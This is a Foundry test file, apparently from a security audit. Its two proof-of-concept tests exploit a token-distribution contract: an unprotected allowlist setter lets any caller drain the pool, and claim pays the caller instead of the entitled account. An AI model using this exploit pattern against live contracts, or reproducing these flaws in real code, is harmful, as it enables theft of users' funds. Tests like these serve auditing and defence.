// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import "forge-std/Test.sol";
import "../src/Protocol.sol";

contract MockToken is IERC20 {
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;
    function mint(address to, uint256 amt) external { balanceOf[to] += amt; }
    function approve(address s, uint256 amt) external returns (bool) { allowance[msg.sender][s] = amt; return true; }
    function transfer(address to, uint256 amt) external returns (bool) { balanceOf[msg.sender] -= amt; balanceOf[to] += amt; return true; }
    function transferFrom(address f, address to, uint256 amt) external returns (bool) { allowance[f][msg.sender] -= amt; balanceOf[f] -= amt; balanceOf[to] += amt; return true; }
}

contract ResidualTest is Test {
    function test_anyoneSetsRoot() public {
        MockToken T = new MockToken();
        Protocol p = new Protocol(address(T));
        T.mint(address(p), 1000e18);

        address attacker = address(0xA11CE);
        bytes32[] memory empty = new bytes32[](0);
        vm.startPrank(attacker);
        p.authorize(attacker, 1000e18);          // rewrites the whole allowlist
        p.claim(attacker, 1000e18, empty);
        vm.stopPrank();

        emit log_named_uint("attacker got", T.balanceOf(attacker));
        assertEq(T.balanceOf(attacker), 1000e18, "unprotected root setter");
    }

    function test_claimPaysCallerNotAccount() public {
        MockToken T = new MockToken();
        Protocol p = new Protocol(address(T));
        T.mint(address(p), 1000e18);
        address victim = address(0xBEEF);
        p.authorize(victim, 100e18);

        address attacker = address(0xA11CE);
        bytes32[] memory empty = new bytes32[](0);
        vm.prank(attacker);
        p.claim(victim, 100e18, empty);          // valid leaf, paid to msg.sender

        emit log_named_uint("attacker got", T.balanceOf(attacker));
        assertEq(T.balanceOf(attacker), 100e18, "claim pays the caller instead of the account");
    }
}
